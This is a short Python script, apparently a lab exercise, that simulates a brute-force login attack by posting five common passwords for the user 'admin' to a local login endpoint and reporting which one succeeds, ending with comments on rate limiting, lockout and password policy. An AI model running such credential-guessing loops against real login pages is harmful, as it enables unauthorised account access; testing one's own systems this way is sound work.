import requests

# This is a simulation of an attacker sending login attempts
url = "http://127.0.0.1:5000/login"

# Target assumes the usernamme is this
username = "admin"

# These are common passwords used in brute force attacks
passwords = ["123", "admin", "password", "1234", "test"]

# Looping through passwords to attempt authentication
for password in passwords:
    payload = {
        "username": username,
        "password": password
    }

    # Simulates automated guessing
    response = requests.post(url, data=payload)

    # Check the response of the server to see if login was successful
    if "Login Successful" in response.text:
        print(f"[SUCCESS] Password found: {password}")
        break
    else:
        print(f"[FAILED] Tried: {password}")
        
# In a secure system, it should fail since there is:
# Rate limitng
# Account lockout
# Strong password policy